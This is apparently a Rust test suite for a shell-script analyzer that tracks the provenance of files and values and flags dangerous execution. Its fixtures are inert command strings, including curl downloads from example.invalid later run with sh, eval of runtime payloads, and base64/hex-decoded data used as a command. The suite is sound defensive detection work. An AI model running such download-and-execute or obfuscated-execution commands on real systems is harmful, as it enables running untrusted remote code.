//! Send inert text to the analyzers. No fixture is a shell program on disk.
use serde_json::Value;
use std::{
    io::Write,
    process::{Command, Stdio},
};

fn review(text: &str, concrete: bool) -> Value {
    let home = tempfile::tempdir().unwrap();
    let mut cmd = if concrete {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_sheath"));
        cmd.args(["analyze", "--json", "--", text]);
        cmd
    } else {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_unpipe"));
        cmd.args(["--json", "-"]);
        cmd
    };
    let mut child = cmd
        .current_dir(home.path())
        .env("HOME", home.path())
        .env_remove("SHEATH_POLICY")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    if !concrete {
        child
            .stdin
            .take()
            .unwrap()
            .write_all(text.as_bytes())
            .unwrap();
    }
    let result = child.wait_with_output().unwrap();
    assert!(result.status.success(), "{result:?}");
    let report: Value = serde_json::from_slice(&result.stdout).unwrap();
    for (id, record) in records(&report).iter().enumerate() {
        assert_eq!(record["id"], id);
        assert!(
            record["inputs"]
                .as_array()
                .unwrap()
                .iter()
                .all(|i| i.as_u64().unwrap() < id as u64)
        );
    }
    report
}
fn records(report: &Value) -> &[Value] {
    report["provenance"]["records"].as_array().unwrap()
}
fn download_execution(report: &Value) -> Option<&str> {
    report["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| f["kind"] == "download_execution")
        .and_then(|f| f["severity"].as_str())
}

// Walk back only from the final command. Unrelated nodes earlier in the
// report cannot make this assertion pass.
fn lineage(report: &Value) -> Vec<&str> {
    lineage_from(
        report,
        report["operations"].as_array().unwrap().last().unwrap(),
    )
}
fn lineage_from<'a>(report: &'a Value, op: &Value) -> Vec<&'a str> {
    let graph = records(report);
    let mut reached = vec![false; graph.len()];
    for id in op["provenance"].as_array().unwrap() {
        reached[id.as_u64().unwrap() as usize] = true;
    }
    let mut result = vec![];
    for (id, node) in graph.iter().enumerate().rev() {
        if reached[id] {
            result.push(node["operation"].as_str().unwrap());
            for input in node["inputs"].as_array().unwrap() {
                reached[input.as_u64().unwrap() as usize] = true;
            }
        }
    }
    result.reverse();
    result
}

#[test]
fn transferred_origin_reaches_execution_but_replacement_and_deletion_clear_it() {
    let prefix = "curl -o input https://example.invalid/demo; cp input other; mv other final";
    for concrete in [false, true] {
        let report = review(&format!("{prefix}; ./final"), concrete);
        assert_eq!(download_execution(&report), Some("high"));
        let chain = lineage(&report);
        for operation in ["download", "copy", "move"] {
            assert!(chain.contains(&operation), "{chain:?}");
        }
        for suffix in [
            "./other",
            "echo replacement >final; ./final",
            "rm final; ./final",
            "cp local final; ./final",
        ] {
            let report = review(&format!("{prefix}; {suffix}"), concrete);
            assert_eq!(download_execution(&report), None, "{suffix}");
            assert!(!lineage(&report).contains(&"download"));
        }
    }
}

#[test]
fn uncertain_branches_preserve_both_sources_and_mark_possible() {
    let report = review(
        r#"if test "$mode" = a; then curl -o tool https://example.invalid/a; else curl -o tool https://example.invalid/b; fi; sh <tool"#,
        false,
    );
    let chain = lineage(&report);
    assert_eq!(download_execution(&report), Some("critical"));
    assert_eq!(
        chain.iter().filter(|v| **v == "download").count(),
        2,
        "{chain:?}"
    );
    assert!(
        records(&report)
            .iter()
            .any(|n| n["operation"] == "branch" && n["possible"] == true)
    );
    let report = review(
        r#"curl -o tool https://example.invalid/a; if test "$mode" = a; then echo replacement >tool; fi; ./tool"#,
        false,
    );
    assert_eq!(download_execution(&report), Some("high"));
    assert!(lineage(&report).contains(&"branch"));
}

#[test]
fn binary_layers_remain_symbolic_and_connected_through_groups() {
    let report = review(
        r#"data=$(printf '%s' "$unknown" | { base64 -d | xxd -r -p; } | gzip -dc | zstd -dc); echo "result=$data""#,
        false,
    );
    let chain = lineage(&report);
    for operation in [
        "reference",
        "printf",
        "pipe",
        "base64_decode",
        "hex_decode",
        "gzip_decompress",
        "zstd_decompress",
        "substitution",
        "assignment",
        "concatenate",
    ] {
        assert!(chain.contains(&operation), "{operation}: {chain:?}");
    }
    assert_ne!(report["severity"], "critical");
    for node in records(&report) {
        if matches!(
            node["operation"].as_str(),
            Some("base64_decode" | "hex_decode" | "gzip_decompress" | "zstd_decompress")
        ) {
            assert_eq!(node["unresolved"], true);
        }
    }
}

#[test]
fn opaque_layers_used_as_a_command_remain_critical() {
    // CF-05. Inert, deliberately invalid encoded data. Analyze only.
    let text =
        r#"one=$(printf test | base64 -d); two=$(echo "$one" | sed s/a/b/ | xxd -r -p); "$two""#;
    for cli in [true, false] {
        let report = review(text, cli);
        let chain = lineage(&report);
        assert!(chain.contains(&"base64_decode") && chain.contains(&"hex_decode"));
        assert_eq!(report["severity"], "critical");
        assert!(
            report["operations"].as_array().unwrap().last().unwrap()["findings"]
                .as_array()
                .unwrap()
                .iter()
                .any(|k| k == "obfuscated_command")
        );
    }
}

#[test]
fn redirected_and_filtered_values_retain_provenance() {
    let report = review(
        "curl https://example.invalid/demo > source; cat source | sed 's/a/b/' >dest; sh dest",
        false,
    );
    assert_eq!(download_execution(&report), Some("critical"));
    let chain = lineage(&report);
    for operation in ["download", "write_file", "read_file", "filter"] {
        assert!(chain.contains(&operation), "{chain:?}");
    }
}

#[test]
fn bounded_output_reports_incomplete_and_does_not_store_text_in_the_graph() {
    let source = format!("x='{}'; echo \"$x\"", "private-value".repeat(500));
    let report = review(&source, false);
    assert_eq!(report["incomplete"], true);
    assert_eq!(report["provenance"]["incomplete"], true);
    assert!(!report["provenance"].to_string().contains("private-value"));
}

#[test]
fn metadata_shares_file_origin_without_implying_execution() {
    let report = review(
        "{ curl https://example.invalid/tool; } >demo; xattr -c demo; chmod +x demo",
        false,
    );
    let origin = records(&report)
        .iter()
        .find(|r| r["operation"] == "write_file")
        .unwrap();
    for op in report["operations"]
        .as_array()
        .unwrap()
        .iter()
        .rev()
        .take(2)
    {
        assert!(
            op["provenance"].as_array().unwrap().contains(&origin["id"]),
            "{op}"
        );
    }
    assert_eq!(download_execution(&report), None);
}

#[test]
fn continued_output_does_not_erase_file_origin() {
    let report = review(
        "curl https://example.invalid/tool >demo; echo text >>demo; sh demo",
        false,
    );
    assert_eq!(download_execution(&report), Some("critical"));
    assert!(lineage(&report).contains(&"append_file"));
}

#[test]
fn written_content_reaching_execution_is_critical_in_both_reviews() {
    for suffix in [
        "chmod +x /tmp/a; /tmp/a",
        "/tmp/a",
        "sh /tmp/a",
        "sh </tmp/a",
        r#"bash -c "zsh /tmp/a""#,
        r#"bash -c "$(cat /tmp/a)""#,
        "chmod +x /tmp/a; $(/tmp/a)",
        "chmod +x /tmp/a; $(echo /tmp/a)",
        "$(cat /tmp/a)",
        r#"code=$(cat /tmp/a); eval "$code""#,
        "env sh /tmp/a",
        r#"bash -c 'zsh "/tmp/a"'"#,
        r#"bash -c 'sh "$1"' _ /tmp/a"#,
        "source /tmp/a",
        "cp /tmp/a /tmp/b; exec /tmp/b",
    ] {
        for concrete in [true, false] {
            let report = review(&format!("echo echo hello > /tmp/a; {suffix}"), concrete);
            assert_eq!(report["severity"], "critical", "{suffix}");
            let actions = report["operations"].as_array().unwrap();
            let executed = actions
                .iter()
                .find(|op| {
                    op["findings"]
                        .as_array()
                        .unwrap()
                        .iter()
                        .any(|kind| kind == "written_execution")
                })
                .unwrap_or_else(|| panic!("{suffix}: {actions:?}"));
            assert_eq!(executed["severity"], "critical");
            assert!(
                lineage_from(&report, executed).contains(&"write_file"),
                "{suffix}: {report}"
            );
        }
    }
}

#[test]
fn dynamic_code_and_ordinary_data_have_different_risks() {
    for concrete in [true, false] {
        for source in [
            r#"bash -c "$runtime_payload""#,
            r#"sh -c "$(cat input)""#,
            r#"env bash -c "$runtime_payload""#,
            r#"read code; eval "$code""#,
            "$(cat input)",
            "bash -c '$runtime_payload'",
            r#"sh "$runtime_script""#,
        ] {
            let report = review(source, concrete);
            assert_eq!(report["severity"], "critical", "{source}");
            assert!(
                report["findings"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .any(|f| f["kind"] == "runtime_execution"),
                "{source}"
            );
        }
        for source in [
            "bash -c 'echo hello'",
            "code='echo hello'; sh -c \"$code\"",
            "echo hello > a; echo a; cat a",
            "echo hello > a; echo $(cat a)",
            "echo hello > a; bash -c 'echo a'",
            "echo hello > a; chmod +x a",
            "echo hello > a; rm a; sh a",
            "echo hello > a; sh other a",
            "echo hello > a; mv a b; ./a",
            "echo hello > a; ./another",
            "echo hello > a; echo 'sh a'",
        ] {
            assert_eq!(review(source, concrete)["severity"], "high", "{source}");
        }
    }
}

#[test]
fn indirect_writers_and_nested_shell_source_share_the_file_table() {
    for source in [
        "echo hello | tee a; sh a",
        "echo hello | tee -a a; sh a",
        "unknown-producer > a; ./a",
        "cp input a; sh a",
        "echo hello >> a; sh a",
        "sh -c 'echo hello > a; sh a'",
        "bash -c 'echo hello > a'; ./a",
        "if test \"$flag\" = yes; then echo hello > a; fi; ./a",
    ] {
        for concrete in [true, false] {
            let report = review(source, concrete);
            assert_eq!(report["severity"], "critical", "{source}: {report}");
            assert!(
                report["findings"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .any(|f| f["kind"] == "written_execution"),
                "{source}"
            );
        }
    }
}

#[test]
fn find_children_link_only_their_own_writes() {
    for concrete in [false, true] {
        for (prefix, written) in [
            (
                "echo first > ./a; echo second > ./b;",
                vec!["$PWD/a", "$PWD/b"],
            ),
            ("echo second > ./b;", vec!["$PWD/b"]),
        ] {
            let source = format!(r"{prefix} find . -exec ./a {{}} \; -exec ./b {{}} \;");
            let report = review(&source, concrete);
            let ops = report["operations"].as_array().unwrap();
            let parent = ops.last().unwrap();
            let children = parent["children"].as_array().unwrap();
            assert_eq!(children.len(), 2);
            assert_eq!(parent["findings"], serde_json::json!(["written_execution"]));
            assert_eq!(
                report["inventory"]["executes"],
                serde_json::json!(["$PWD/a", "$PWD/b"])
            );
            assert_eq!(
                report["inventory"]["write_then_execute"],
                serde_json::json!(written)
            );
            for (i, path) in ["$PWD/a", "$PWD/b"].iter().enumerate() {
                let child = &children[i];
                if let Some(writer) = written.iter().position(|p| p == path) {
                    let id = ops[writer]["provenance"]
                        .as_array()
                        .unwrap()
                        .iter()
                        .find(|id| {
                            records(&report)[id.as_u64().unwrap() as usize]["operation"]
                                == "write_file"
                        })
                        .unwrap();
                    assert_eq!(child["provenance"], serde_json::json!([id]));
                    assert_eq!(child["findings"], serde_json::json!(["written_execution"]));
                    assert_eq!(child["severity"], "critical");
                    assert!(parent["provenance"].as_array().unwrap().contains(id));
                } else {
                    assert_eq!(child["provenance"], serde_json::json!([]));
                    assert_eq!(child["findings"], serde_json::json!([]));
                }
            }
        }
    }
}

#[test]
fn repeated_child_tools_keep_distinct_runtime_evidence() {
    for concrete in [false, true] {
        let report = review(
            r#"find . -exec sh -c "$first" \; -exec sh -c "$second" \;"#,
            concrete,
        );
        let parent = &report["operations"][0];
        let children = parent["children"].as_array().unwrap();
        assert_eq!(children.len(), 2, "{parent}");
        for child in children {
            assert_eq!(
                child["findings"],
                serde_json::json!(["runtime_execution"]),
                "{parent}"
            );
            assert_eq!(child["provenance"].as_array().unwrap().len(), 1);
        }
        assert_ne!(children[0]["provenance"], children[1]["provenance"]);
        assert_eq!(parent["findings"], serde_json::json!(["runtime_execution"]));
    }
}

#[test]
fn nested_children_preserve_different_execution_kinds() {
    let source = r#"echo fixture > a; find . -exec env sh a \; -exec env sh -c "$payload" \;"#;
    for concrete in [false, true] {
        let report = review(source, concrete);
        let parent = &report["operations"][1];
        assert_eq!(
            parent["findings"],
            serde_json::json!(["written_execution", "runtime_execution"])
        );
        for (i, kind) in ["written_execution", "runtime_execution"]
            .iter()
            .enumerate()
        {
            let wrapper = &parent["children"][i];
            let shell = &wrapper["children"][0];
            assert_eq!(wrapper["findings"], serde_json::json!([kind]));
            assert_eq!(shell["findings"], wrapper["findings"]);
            assert_eq!(shell["provenance"], wrapper["provenance"]);
            assert_eq!(lineage_from(&report, shell).contains(&"write_file"), i == 0);
        }
    }
}
